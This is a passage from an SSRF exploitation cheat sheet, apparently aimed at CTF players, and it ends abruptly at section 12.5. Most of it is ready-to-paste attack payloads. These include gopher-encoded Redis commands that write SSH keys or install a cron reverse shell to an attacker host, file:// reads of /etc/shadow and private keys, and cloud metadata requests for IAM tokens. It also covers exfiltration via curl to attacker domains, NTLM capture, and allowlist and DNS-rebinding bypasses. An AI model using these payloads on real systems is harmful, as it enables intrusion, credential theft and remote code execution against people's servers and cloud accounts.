Hostnames can have a trailing dot ("absolute" FQDN). Suffix-match validators usually forget:

```
http://expected.com./           # may pass strict equality
http://localhost./
http://169.254.169.254./
```

### 4.8 The "underscore" trick (rare)

Some libraries allow `_` in hostnames (it's invalid per RFC, but tolerated):

```
http://internal_service/api
http://_meta.internal/
```

---

## 5. Protocol/scheme arsenal

What schemes give you what — tag which fetcher supports which.

### 5.1 Scheme matrix

| Scheme     | What it does                                       | Supported by                       |
|------------|----------------------------------------------------|-------------------------------------|
| `http://`  | Standard HTTP                                      | All                                 |
| `https://` | TLS HTTP                                            | All                                 |
| `file://`  | Local filesystem read                              | Python `urllib`, Java `URL`, PHP `file_get_contents`, .NET `WebClient`, libcurl |
| `ftp://`   | FTP — file fetch                                   | curl, Python `urllib`, Java         |
| `sftp://`  | SSH-FTP                                            | libcurl with libssh                 |
| `gopher://`| **Arbitrary TCP bytes** — RCE-grade superpower     | libcurl (PHP cURL, Python pycurl)   |
| `dict://`  | Dict server (also Redis banner-grab)               | libcurl                             |
| `ldap://`  | LDAP — credential theft, JNDI RCE                  | Java URL, libcurl with libldap      |
| `ldaps://` | LDAP TLS                                           | same                                |
| `jar://`   | Fetch remote JAR, read member                      | Java `URL`                          |
| `netdoc://`| Java legacy for FTP-by-URL                         | Java `URL` (pre-Java 9)             |
| `mailto:`  | Open mail client (browser-side); send mail from server (libcurl SMTP) | libcurl |
| `telnet://`| Raw TCP                                            | libcurl                             |
| `smb://`   | SMB share read                                     | libcurl with smb, Java `URL`        |
| `file://attacker/share/x` | NTLM theft on Windows                | .NET `WebClient`, Java `URL` (Windows) |
| `imap://`  | IMAP                                               | libcurl                             |
| `pop3://`  | POP3                                               | libcurl                             |
| `smtp://`  | SMTP                                               | libcurl                             |
| `php://`   | PHP stream wrappers (LFI inside PHP fetcher)       | PHP `file_get_contents`, `fopen`    |
| `data://`  | Data URL — inline payload                          | PHP `file_get_contents`, some browsers |
| `blob://`  | Browser-only                                       | n/a                                 |
| `jdbc://`  | JDBC connection — SQL via SSRF if Java tries to parse | Java apps that route through driver |
| `chrome://`| Chrome-only (headless renderer)                    | Puppeteer-style                     |
| `chrome-extension://` | same                                    | same                                |
| `view-source:http://internal/` | reveal source                | browser renderers                   |
| `intent://`| Android                                            | Android WebView                     |
| `glob://`  | PHP glob wrapper — file enum                       | PHP `file_get_contents`             |
| `compress.zlib://` | PHP — decompress and read on the fly       | PHP                                 |
| `phar://`  | PHP — fetch + deserialize → RCE                    | PHP `file_get_contents`             |
| `expect://`| PHP — execute via expect (only with extension)     | PHP `expect` ext                    |

### 5.2 file:// — LFI through SSRF

```
file:///etc/passwd
file:///etc/shadow
file:///flag
file:///root/.ssh/id_rsa
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/self/maps
file:///proc/self/cwd/app.py
file:///var/run/docker.sock                    # only if app can open socket file
file:///c:/windows/win.ini
file:///c:/inetpub/wwwroot/web.config
file://localhost/etc/passwd                    # host-qualified
file:////etc/passwd                            # quad-slash
file://attacker/share/exfil.txt                # SMB on Windows = NTLM theft
```

**Java `file://` quirks:**
- `file:/etc/passwd` (single slash) works in Java URL.
- `file:////etc/passwd` UNC form works in Windows.

### 5.3 PHP wrappers — when PHP is the fetcher

```
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/read=string.rot13/resource=/flag
php://filter/convert.iconv.utf-8.utf-16/resource=/flag
php://input                                              # body becomes the resource
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
data://text/plain,<?php system('id'); ?>
expect://id                                              # if expect.so loaded
phar:///tmp/x.phar/y                                     # deserialize phar → RCE
compress.zlib://file:///etc/passwd                       # alt read
```

### 5.4 dict:// — Redis banner and basic commands

```
dict://127.0.0.1:6379/info                              # Redis INFO
dict://127.0.0.1:11211/stats                            # Memcached stats
dict://127.0.0.1:6379/CONFIG:SET:dir:/var/spool/cron/
dict://127.0.0.1:6379/SET:foo:bar                       # SET command (cURL sends as single-line)
```

### 5.5 ldap:// — JNDI and creds

```
ldap://attacker.com/o=anyref                            # bind, leak creds via referral
ldap://127.0.0.1:389/cn=admin                           # internal LDAP query
ldap://attacker.com/#javax.naming.directory.InitialDirContext
```

JNDI lookup (Java) on `ldap://attacker.com/Exploit` → if app calls `InitialContext.lookup(url)` → Log4Shell-style RCE.

### 5.6 jar:// (Java)

```
jar:http://attacker.com/x.jar!/META-INF/MANIFEST.MF
jar:file:///tmp/x.jar!/x.class
```

App fetches the JAR, unpacks, reads. Combine with zip slip:
- Craft `x.jar` containing a member `../../../../tmp/payload.sh` → on extraction, escapes to `/tmp/payload.sh`.

### 5.7 smb:// + UNC paths

- Windows app fetches `\\attacker.com\share\foo`: Windows automatically sends NTLM creds. Run `responder` to capture and crack.
- `file://attacker.com/x` on Windows = same effect.

```
\\attacker.com\share\foo
file:////attacker.com/share/foo
smb://attacker.com/share/foo
```

---

## 6. Gopher protocol smuggling — the crown jewel

`gopher://` lets you write **arbitrary bytes** to a TCP socket. That means: smuggle a full Redis command set, MySQL packet, SMTP conversation, HTTP POST, anything text-protocol.

**Syntax:** `gopher://host:port/_<URL-encoded-payload>`. The leading underscore is the gopher "selector" — it's discarded by the server; everything after gets written raw to the socket.

**CRLF encoding**: `\r\n` MUST be encoded as `%0d%0a` (or `%0D%0A`). Many CTF gopher payloads fail because of un-encoded CRLF. Always double-encode if going through nested query strings.

### 6.1 Redis → RCE via SSH key write

Pre-conditions: Redis is bound to localhost, no AUTH required, the running user is `redis` and has a home dir like `/var/lib/redis` or `/home/redis` with `.ssh/authorized_keys` writable.

The plain-text Redis command sequence:

```
flushall
config set dir /root/.ssh/
config set dbfilename authorized_keys
set x "\n\nssh-rsa AAAA...your-pubkey... attacker\n\n"
save
```

URL-encoded as a gopher payload (notice every `\r\n` becomes `%0d%0a`):

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2433%0D%0A%0A%0Assh-rsa%20AAAA...%20attacker%40evil%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2410%0D%0A/root/.ssh/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%2415%0D%0Aauthorized_keys%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

That uses RESP (Redis serialization protocol — `*N\r\n$len\r\nbulk\r\n`). The simpler inline-command form (one command per line, just CRLF separated):

```
gopher://127.0.0.1:6379/_flushall%0D%0Aconfig%20set%20dir%20%2Froot%2F.ssh%2F%0D%0Aconfig%20set%20dbfilename%20authorized_keys%0D%0Aset%20x%20%22%5Cn%5Cnssh-rsa%20AAAA...%20attacker%5Cn%5Cn%22%0D%0Asave%0D%0Aquit%0D%0A
```

Redis ≥3.2 will accept inline commands. For Redis ≥4.x with protected-mode on but local access, this still works because the fetcher itself is local.

### 6.2 Redis → RCE via cron (when SSH keys not the right path)

Same idea, different file:

```
config set dir /var/spool/cron/
config set dbfilename root                    # depends on distro path
set x "\n* * * * * bash -i >& /dev/tcp/atk/9001 0>&1\n"
save
```

URL-encoded into gopher:

```
gopher://127.0.0.1:6379/_flushall%0D%0Aconfig%20set%20dir%20%2Fvar%2Fspool%2Fcron%2F%0D%0Aconfig%20set%20dbfilename%20root%0D%0Aset%20x%20%22%5Cn%2A%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fatk%2F9001%200%3E%261%5Cn%22%0D%0Asave%0D%0Aquit%0D%0A
```

### 6.3 Redis → RCE via master/replica (CVE-2022-0543 style, Redis 4.x+)

Modern Redis ships with `MODULE LOAD` which can be reached by replicating from an attacker-controlled "master":

```
SLAVEOF attacker.com 6379
CONFIG SET dbfilename "module.so"
CONFIG SET dir "/tmp/"
# attacker's fake master sends the .so to the replica; replica writes it; load
MODULE LOAD /tmp/module.so
# module exports system.exec
SYSTEM.EXEC "id"
```

Tooling: `redis-rogue-server` (n0b0dyCN). Generates a fake master + .so payload.

### 6.4 Memcached via gopher

Memcached's text protocol is even simpler:

```
set key 0 60 6
foobar
```

Encoded:

```
gopher://127.0.0.1:11211/_set%20key%200%2060%206%0D%0Afoobar%0D%0A
```

Famous attack: if app serializes Python pickle/PHP serialize into memcached, write a malicious serialized blob → app fetches & deserializes → RCE.

### 6.5 SMTP via gopher

```
gopher://127.0.0.1:25/_HELO%20atk%0D%0AMAIL%20FROM%3A%3Cattacker%40atk.com%3E%0D%0ARCPT%20TO%3A%3Croot%40victim%3E%0D%0ADATA%0D%0ASubject%3A%20pwn%0D%0A%0D%0AHi%0D%0A.%0D%0AQUIT%0D%0A
```

Result: server sends mail as itself — useful for SSRF chains (admin notify, password reset, internal mailer).

### 6.6 MySQL via gopher

MySQL protocol is binary; not trivial. But a connect+auth-bypass-via-old-protocol is possible. Use `gopherus`:

```bash
gopherus --exploit mysql --user root --command 'select load_file("/flag")'
```

Output is a ready-to-paste `gopher://` URL.

### 6.7 PostgreSQL via gopher

```bash
gopherus --exploit postgresql
# requires creds; uses COPY FROM PROGRAM if superuser → RCE
```

### 6.8 HTTP POST smuggle

Want to fire a *POST* with body to an internal endpoint that only accepts POST? Gopher lets you craft the raw HTTP request:

```
POST /admin/users HTTP/1.1
Host: internal:8080
Content-Type: application/json
Content-Length: 27

{"role":"admin","u":"me"}
```

Encoded:

```
gopher://internal:8080/_POST%20%2Fadmin%2Fusers%20HTTP%2F1.1%0D%0AHost%3A%20internal%3A8080%0D%0AContent-Type%3A%20application%2Fjson%0D%0AContent-Length%3A%2027%0D%0A%0D%0A%7B%22role%22%3A%22admin%22%2C%22u%22%3A%22me%22%7D
```

Important: `Content-Length` MUST match the body length exactly, or the server will hang waiting for more bytes.

### 6.9 gopherus tool

```bash
# Install
git clone https://github.com/tarunkant/Gopherus && cd Gopherus && python2 gopherus.py --help

# Generate Redis cron payload
python2 gopherus.py --exploit redis
# > Reverse shell                # choose option
# > IP: atk.com  Port: 9001
# Outputs the gopher:// URL

# Memcached PHP object
python2 gopherus.py --exploit memcached

# MySQL
python2 gopherus.py --exploit mysql
```

Always re-URL-encode the output if pasting into a JSON body or another query string (CRLF gets eaten otherwise).

### 6.10 Double-URL-encoding for nested contexts

If the SSRF sink is `https://api/fetch?u=<URL>` and `u` is URL-decoded once before fetching, your gopher payload's `%0D%0A` becomes `\r\n` literal which the outer HTTP parser eats. Solution: encode CRLF as `%250d%250a` so after one decode it's still `%0d%0a`.

### 6.11 PHP cURL gopher one-liner — Redis SSH key

Sane app code:

```php
$url = $_GET['u'];
$c = curl_init($url);
curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
echo curl_exec($c);
```

Payload (encode the gopher URL into `u=`):

```
?u=gopher%3A%2F%2F127.0.0.1%3A6379%2F_flushall%250D%250Aconfig%2520set%2520dir%2520%252Froot%252F.ssh%252F%250D%250Aconfig%2520set%2520dbfilename%2520authorized_keys%250D%250Aset%2520x%2520%2522%255Cn%255Cnssh-rsa%2520AAAA%2520atk%255Cn%255Cn%2522%250D%250Asave%250D%250Aquit%250D%250A
```

(Confirm CRLF survives one decode level.)

---

## 7. Cloud metadata endpoints

The single most valuable thing in a real-world or modern CTF SSRF. Each cloud has its own IP + header dance.

### 7.1 AWS — 169.254.169.254 (IMDSv1 + IMDSv2)

**IMDSv1 (legacy, no auth header):**

```
GET http://169.254.169.254/latest/meta-data/
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
GET http://169.254.169.254/latest/user-data
GET http://169.254.169.254/latest/dynamic/instance-identity/document
GET http://169.254.169.254/latest/meta-data/hostname
GET http://169.254.169.254/latest/meta-data/public-ipv4
GET http://169.254.169.254/latest/meta-data/security-groups
GET http://169.254.169.254/latest/meta-data/ami-id
```

The JSON returned from `.../security-credentials/ROLE_NAME` contains `AccessKeyId`, `SecretAccessKey`, `Token` — paste into `aws configure` and you're the role.

**IMDSv2 (token-required):**

```
# Step 1 — get token (MUST be PUT, with TTL header)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Response: a long token string

# Step 2 — use token
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: <TOKEN>
```

**The CTF problem with IMDSv2**: SSRF sinks usually only do GET. You need:
- A sink that supports method change (raw HTTP, or `method=PUT` param).
- A sink that lets you set arbitrary headers (Host injection → TTL header).
- Header smuggling via gopher (you can craft `PUT /latest/api/token HTTP/1.1\r\nX-aws-ec2-metadata-token-ttl-seconds: 21600` exactly).
- Or — find a workload using IMDSv1 fallback (`HttpEndpoint: enabled` with `HttpTokens: optional`).

**IMDSv2 gopher fetch:**

```
gopher://169.254.169.254:80/_PUT%20%2Flatest%2Fapi%2Ftoken%20HTTP%2F1.1%0D%0AHost%3A%20169.254.169.254%0D%0AX-aws-ec2-metadata-token-ttl-seconds%3A%2021600%0D%0AContent-Length%3A%200%0D%0A%0D%0A
```

Reads response → parse token → second gopher request with token header.

**AWS shortcuts:**
- DNS: `instance-data` resolves inside EC2 (`http://instance-data/`).
- DNS: `metadata` shortname.

**ECS task metadata** (when running in ECS Fargate):

```
GET http://169.254.170.2/v2/credentials/                               # legacy
GET http://169.254.170.2/v2/credentials/<UUID>                         # legacy
GET ${ECS_CONTAINER_METADATA_URI_V4}/task                              # newer
# Also: env vars AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
```

**AWS Lambda** has no IMDS but exposes env vars containing creds via `/proc/self/environ` (file:// LFI).

### 7.2 GCP — metadata.google.internal / 169.254.169.254

**Header REQUIRED**: `Metadata-Flavor: Google`.

```
GET http://metadata.google.internal/computeMetadata/v1/
Metadata-Flavor: Google

GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
Metadata-Flavor: Google

GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email
GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes
GET http://metadata.google.internal/computeMetadata/v1/project/project-id
GET http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys
GET http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true
GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=<URL>
```

Without the header → 403. So GCP SSRF needs **header-injection** capability — or `Metadata-Flavor` reflected from a user-controlled spot — or use the `X-Google-Metadata-Request: True` legacy header (older endpoints).

**GCP via gopher** when header injection is impossible directly:

```
gopher://metadata.google.internal:80/_GET%20%2FcomputeMetadata%2Fv1%2Finstance%2Fservice-accounts%2Fdefault%2Ftoken%20HTTP%2F1.1%0D%0AHost%3A%20metadata.google.internal%0D%0AMetadata-Flavor%3A%20Google%0D%0A%0D%0A
```

The token JSON contains an `access_token` you can paste into `gcloud auth activate-service-account`.

### 7.3 Azure — 169.254.169.254 (Instance Metadata Service)

**Header REQUIRED**: `Metadata: true`.

```
GET http://169.254.169.254/metadata/instance?api-version=2021-02-01
Metadata: true

GET http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
Metadata: true

GET http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net
Metadata: true

GET http://169.254.169.254/metadata/identity/info?api-version=2018-02-01
Metadata: true
```

**For Azure App Service (Managed Identity)**:

```
GET %IDENTITY_ENDPOINT%?resource=https://management.azure.com/&api-version=2017-09-01
X-IDENTITY-HEADER: %IDENTITY_HEADER%
```

The env vars `IDENTITY_ENDPOINT` and `IDENTITY_HEADER` are set in the worker process — read via `/proc/self/environ`.

### 7.4 DigitalOcean

```
GET http://169.254.169.254/metadata/v1.json
GET http://169.254.169.254/metadata/v1/
GET http://169.254.169.254/metadata/v1/user-data
GET http://169.254.169.254/metadata/v1/hostname
GET http://169.254.169.254/metadata/v1/region
GET http://169.254.169.254/metadata/v1/interfaces/public/0/ipv4/address
```

No auth — drop-in SSRF win.

### 7.5 Alibaba Cloud

```
GET http://100.100.100.200/latest/meta-data/
GET http://100.100.100.200/latest/meta-data/ram/security-credentials/
GET http://100.100.100.200/latest/meta-data/instance-id
GET http://100.100.100.200/latest/meta-data/region-id
GET http://100.100.100.200/latest/dynamic/instance-identity/document
```

`100.100.100.200` — not link-local; easy to forget.

### 7.6 IBM Cloud

```
GET http://169.254.169.254/metadata/v1/instance
GET http://169.254.169.254/instance_identity/v1/token (POST)

# Or for older:
GET http://169.254.169.254/metadata/v1/secure
```

### 7.7 Oracle Cloud (OCI)

```
GET http://169.254.169.254/opc/v2/instance/
Authorization: Bearer Oracle

GET http://169.254.169.254/opc/v2/identity/cert.pem
GET http://169.254.169.254/opc/v2/identity/key.pem
```

Note the **Bearer Oracle** literal — strange but real.

### 7.8 Hetzner / Linode / Vultr / OVH

```
# Hetzner
GET http://169.254.169.254/hetzner/v1/metadata

# Linode
GET http://169.254.169.254/v1/

# Vultr
GET http://169.254.169.254/v1.json
GET http://169.254.169.254/v1/user-data

# OVH
GET http://169.254.169.254/

# Scaleway
GET http://169.254.42.42/conf
GET http://169.254.42.42/user_data
```

### 7.9 Kubernetes inside the pod

```
# In-pod service account token + ca + namespace
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
file:///var/run/secrets/kubernetes.io/serviceaccount/namespace

# Internal API server (need the SA token from above as Bearer)
GET https://kubernetes.default.svc.cluster.local/api/v1/namespaces/default/pods/
Authorization: Bearer <TOKEN>

GET https://10.96.0.1/api/v1/namespaces/kube-system/secrets
Authorization: Bearer <TOKEN>

# Kubelet (rarely auth'd in CTF)
GET http://NODE_IP:10255/pods                     # read-only port
GET https://NODE_IP:10250/pods                    # rw, usually auth'd but check
POST https://NODE_IP:10250/run/<ns>/<pod>/<container>      # exec via kubelet API
```

### 7.10 Docker

```
file:///var/run/docker.sock                         # only if app can open Unix socket via file://
http+unix:///var/run/docker.sock:/containers/json   # some libs support this
```

Inside a container, the host docker daemon is often at:

```
http://172.17.0.1:2375/containers/json              # if API exposed (dangerous default)
http://172.17.0.1:2376/                             # TLS
```

If reachable + no auth → create a privileged container, mount host /, write to crontab → host RCE.

### 7.11 Cloud-detection decision tree

```
HTTP fetcher works → try Collaborator first
        ↓
Check Server header / cert CN of internal hits:
  ├─ Server: AmazonS3 / x-amz-* → AWS
  ├─ Server: GSE / x-goog-* → GCP
  ├─ Server: Microsoft-Azure / x-ms-* → Azure
  ├─ x-do-* / DigitalOcean → DigitalOcean
  └─ ASN / IP block lookup of resolved internal hostnames
        ↓
Then hit the matching metadata endpoint with required header.
        ↓
Unsure? Hit ALL of them in parallel — only one will respond 200.
```

### 7.12 Cloud meta one-liner spray

Throw this list at the sink, parse responses:

```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/metadata/v1.json
http://100.100.100.200/latest/meta-data/
http://169.254.170.2/v2/credentials/
http://169.254.42.42/conf
http://[fd00:ec2::254]/latest/meta-data/
```

Any HTTP 200 + JSON → win.

---

## 8. DNS rebinding — when validation and fetch are two requests

The classic TOCTOU SSRF defense bypass.

### 8.1 The setup

```
[App] -- DNS resolve attacker-name --> [resolver]
         resolver returns 1.2.3.4 (attacker.com)
[App] checks 1.2.3.4 against allowlist → "not internal" → OK
[App] -- HTTP GET attacker-name --> [resolver]
         resolver returns 127.0.0.1 (TTL=0)
[App] connects to 127.0.0.1
```

This works because the *validator* did one DNS resolution, the *fetcher* did another, and the answer changed in between.

### 8.2 Tooling

| Tool                                        | Use                                                                |
|---------------------------------------------|--------------------------------------------------------------------|
| **rbndr.us**                                | `<IP1-hex>.<IP2-hex>.rbndr.us` — alternates between IP1 and IP2 on each query |
| **1u.ms**                                   | `make-XX.XX.XX.XX-rebind-YY.YY.YY.YY.1u.ms` — controlled rebind     |
| **lock.cmpxchg8b.com** (Tavis)              | repudiator — round-robin DNS                                       |
| **Singularity** (NCC Group)                 | full framework, browser-driven rebinding for SSRF in PoC chains    |
| **DNSChef**                                 | run your own DNS server, custom responses                          |

### 8.3 rbndr.us — simplest

Hostname format: `<HEX1>.<HEX2>.rbndr.us` alternates A records between the two IPs.

Example: rebind between `7f000001` (127.0.0.1) and `01020304` (1.2.3.4):

```
http://7f000001.01020304.rbndr.us/
```

Use the public-IP one in validation, server flips to loopback on real fetch.

### 8.4 When rebinding fails

- **Resolver cache** — if app uses `requests` (Python) which caches DNS at OS level for the process lifetime, you may only get ONE answer.
- **Pinning** — modern hardened clients pin the resolved IP after first lookup until response.
- **Browser pin** — Chrome/Firefox pin for some seconds.

Defeat with:
- Many parallel requests (race the pin).
- `0u.ms`-style super-fine-grained control.
- Hostname with TTL=0 plus per-query random answer.

### 8.5 Singularity quick install

```bash
git clone https://github.com/nccgroup/singularity
cd singularity && go build -o sing ./cmd/sing
sudo ./sing -p 80 -dns 53 -a "127.0.0.1=>1.2.3.4"
```

Run on a VPS, point your `*.singularity.example.com` NS records at it.

---

## 9. Bypass techniques — allowlist, regex, suffix, length

### 9.1 Allowlist `*.attacker.com`

```
attacker.com.evil.com                            # suffix bypass
evil.com/attacker.com                            # path
evil.com?attacker.com                            # query
evil.com#attacker.com                            # fragment
attacker.com@evil.com                            # userinfo
```

### 9.2 Regex `^https?://attacker\.com/`

```
http://attacker.com.evil.com/                    # suffix
http://attacker.com@evil.com/                    # userinfo
http://evil.com#http://attacker.com/             # fragment
http://attacker.com:80@evil.com/                 # userinfo+port
http://attacker.com\@evil.com/                   # backslash
```

### 9.3 Length filter

- Use IP forms (decimal, octal) — shorter.
- Use bare hostnames in /etc/hosts equivalents (`localhost`, `m`, etc).
- Use shortener: tinyurl-style (if egress to internet allowed).

### 9.4 Suffix check (`.png`, `.jpg`)

Validator: `if not url.endswith('.png'): abort()`.

```
http://attacker.com/?x=.png
http://attacker.com/#.png
http://attacker.com/anything.png
http://attacker.com/foo.png?actual=evil
http://attacker.com/foo.png/../bar
```

`urlparse` strips fragment before reading suffix? Depends. Test both `?` and `#`.

### 9.5 Case-sensitivity

```
HTTP://allowed.com/                              # uppercase scheme
http://ALLOWED.com/                              # uppercase host
HtTp://AlLoWeD.com/
```

### 9.6 URL encoding (single, double, mixed, partial)

```
%68%74%74%70%3a%2f%2f127.0.0.1/                  # whole scheme encoded
http://%31%32%37.%30.%30.%31/                    # encoded IP
http://%6c%6f%63%61%6c%68%6f%73%74/              # encoded "localhost"
http%3A%2F%2F127.0.0.1%2F                        # decode once
http%253A%252F%252F127.0.0.1%252F                # decode twice
```

### 9.7 Unicode normalization

```
http://①②⑦.0.0.1/                                # circled digits
http://127.0.0.１/                                # fullwidth 1
http://localhоst/                                # cyrillic 'о'
```

The validator does `host.lower()` but not `unicodedata.normalize` — fetcher might canonicalize.

### 9.8 HTTPS-only

```
https://0/                                       # 0 = 0.0.0.0 = localhost
https://[::]/                                    # IPv6 unspecified
https://127.0.0.1/  + accept --insecure          # the fetcher's CA verify is the blocker
```

If `verify=False` not set, the fetch fails TLS. Trick: have `127.0.0.1` listening with attacker-CA cert, or use `https://localhost/` with self-signed certs the app trusts.

### 9.9 Redirect-based bypass

If only HEAD request is validated, or only initial URL is validated:

1. Submit allowed `https://attacker.com/` URL.
2. Server returns `302 Location: http://127.0.0.1/`.
3. Fetcher follows redirect — bypass complete.

Tools:
- Set up a tiny redirect endpoint: `https://atk.com/r?u=http://169.254.169.254/...`
- Use `meta http-equiv="refresh"` or `Location:` 302.

### 9.10 Open-redirect chaining

Find an open redirect on the *allowed* host:

```
https://allowed.com/login?return=http://169.254.169.254/
```

Submit that — validator says "host is allowed.com" — fetcher follows the return URL.

### 9.11 CNAME redirect to internal IP

Set up `evil.attacker.com` as a `CNAME` to an internal hostname:

```
evil.attacker.com  CNAME  internal-api.target.com
```

App validates `evil.attacker.com` (public, OK), DNS resolves to internal IP.

### 9.12 DNS rebinding TOCTOU

Already covered in §8.

### 9.13 Encoded special chars

When `:`, `@`, `?`, `#`, `/` are filtered:

```
%3a, %40, %3f, %23, %2f
```

Combine with double encoding.

### 9.14 Bypass `HTTP://` block via gopher

If allowlist only checks the literal `http`/`https` scheme string but the fetcher (libcurl) accepts gopher:

```
gopher://127.0.0.1:6379/_...
```

Validator sees scheme as "gopher" — doesn't match its denylist of "http(s) localhost" — passes.

---

## 10. Blind SSRF — when no response is reflected

Order of preference: **OOB > Time > Differential > Error-content**.

### 10.1 OOB DNS

```
http://YOUR.oastify.com/probe
gopher://YOUR.oastify.com:80/_GET%20/%20HTTP/1.1%0D%0AHost%3A%20YOUR.oastify.com%0D%0A%0D%0A
```

Even when egress is blocked, **DNS resolution often leaks** because resolvers are usually allowed (DNS-only firewall config).

### 10.2 OOB HTTP

```
http://YOUR.oastify.com/$(id)                          # if app does shell-interpolation
http://YOUR.oastify.com/?exfil=$(curl 169.254.169.254/latest/meta-data/iam/security-credentials/)
```

### 10.3 OOB SMB

Windows targets: SMB request leaks NTLM creds to attacker SMB listener (responder).

### 10.4 OOB LDAP

```
ldap://YOUR.attacker.com/
```

### 10.5 Time-based

| Test                                          | Open/match            | Closed/no-match     |
|-----------------------------------------------|-----------------------|---------------------|
| `http://127.0.0.1:22/`                        | fast (connection accept) | fast RST       |
| `http://127.0.0.1:7777/`                      | fast RST              | timeout (firewalled) |
| `gopher://127.0.0.1:6379/_sleep%2010%0D%0A`   | 10s (Redis SLEEP)     | error               |

Bit-by-bit time oracle for blind exfil:

```
gopher://127.0.0.1:6379/_eval%20%22if%20redis.call('GET','flag'):sub(1,1)=='a'%20then%20redis.call('DEBUG','SLEEP',5)%20end%22%200%0D%0A
```

### 10.6 Differential — status / length

Send two payloads where only one should succeed. Compare:
- Response status (200 vs 500)
- Response length (different by a few bytes)
- Response time (>1s vs <100ms)

### 10.7 Error-based

```
http://internal:NN/                              # connection error message reveals "Connection refused" vs "No route"
file:///nonexistent                              # error reveals filesystem layout
http://internal/with/path/<crafted>              # 4xx leaks endpoint info
```

### 10.8 Side channels

- App writes a log line per fetch — check public log endpoint.
- App caches the response — check cache (`?cache=1`).
- App stores response in DB — check `/products?q=<unique>`.
- App emits webhook on success — check destination.

---

## 11. Port scanning via SSRF

### 11.1 Common internal ports

| Port    | Service                        |
|---------|--------------------------------|
| 22      | SSH                            |
| 25      | SMTP                           |
| 53      | DNS                            |
| 80      | HTTP                           |
| 443     | HTTPS                          |
| 873     | rsync                          |
| 1433    | MSSQL                          |
| 1521    | Oracle DB                      |
| 2049    | NFS                            |
| 2375    | Docker API (unauth)            |
| 2376    | Docker API (TLS)               |
| 2379    | etcd                           |
| 3306    | MySQL                          |
| 3389    | RDP                            |
| 5000    | Flask default / Docker Registry |
| 5432    | PostgreSQL                     |
| 5601    | Kibana                         |
| 5984    | CouchDB                        |
| 6379    | Redis                          |
| 7001    | WebLogic                       |
| 7474    | Neo4j                          |
| 8000    | Django default                 |
| 8008    | HTTP alt                       |
| 8009    | Tomcat AJP                     |
| 8080    | HTTP alt                       |
| 8081    | HTTP alt                       |
| 8086    | InfluxDB                       |
| 8088    | Hadoop                         |
| 8443    | HTTPS alt                      |
| 8500    | Consul                         |
| 8888    | HTTP alt                       |
| 9000    | PHP-FPM, SonarQube, Portainer  |
| 9001    | reverse-shell common           |
| 9042    | Cassandra                      |
| 9092    | Kafka                          |
| 9200    | Elasticsearch                  |
| 9300    | Elasticsearch transport        |
| 10250   | kubelet API                    |
| 10255   | kubelet read-only              |
| 11211   | Memcached                      |
| 15672   | RabbitMQ mgmt                  |
| 25565   | Minecraft                      |
| 27017   | MongoDB                        |
| 50070   | Hadoop NameNode                |
| 50090   | Hadoop                         |
| 61613   | ActiveMQ STOMP                 |

### 11.2 Burp Intruder list

Copy ports into Intruder with payload type "Numbers". Set sink URL to `http://127.0.0.1:§PORT§/`. Compare response time + status.

### 11.3 Recognizing services by error

| Service        | Connect response signature                                        |
|----------------|-------------------------------------------------------------------|
| SSH            | Banner `SSH-2.0-OpenSSH_8.X` in body                              |
| HTTP           | HTML, JSON, or Server header reflects                             |
| Redis          | `-ERR unknown command` for GET to it; or `+PONG` for `info` cmd   |
| Memcached      | `ERROR` for GET; `STAT pid ...` for stats                         |
| MySQL          | Binary handshake; protocol version byte                           |
| Postgres       | Binary; `E\0\0\0...` error                                        |
| SMTP           | `220 mail.server.com ESMTP`                                       |
| FTP            | `220 (vsFTPd 3.0.X)`                                              |
| Elasticsearch  | `{"name": ..., "cluster_name": ...}`                              |
| MongoDB        | Binary OP_REPLY                                                   |
| Docker API     | `{"message":"page not found"}` or `[{"Id":"..." docker JSON      |

---

## 12. SSRF → RCE chains (the money)

### 12.1 Gopher → Redis → SSH key write → SSH in as root

Full chain (laid out top to bottom):

1. SSRF sink: `?url=` accepts gopher.
2. Probe: send `dict://127.0.0.1:6379/info` → response contains Redis version → confirmed.
3. Generate gopher payload (§6.1).
4. Submit gopher URL → SSH key written.
5. `ssh -i private root@target.com` → root shell → `cat /flag`.

### 12.2 Gopher → Redis → cron → reverse shell

§6.2 payload → wait ≤60s for cron tick → reverse shell at attacker:9001.

### 12.3 Gopher → Redis → MODULE LOAD → exec

§6.3, requires Redis 4.x+ and external attacker server (master/replica).

### 12.4 Gopher → Memcached → pickle deserialize → Python RCE

Many Python apps serialize cached objects with `pickle.dumps`. If you can write into memcached + know the key, write a `pickle` payload that calls `__reduce__` → arbitrary Python on next cache read.

### 12.5 Gopher → MySQL → load_file('/flag')

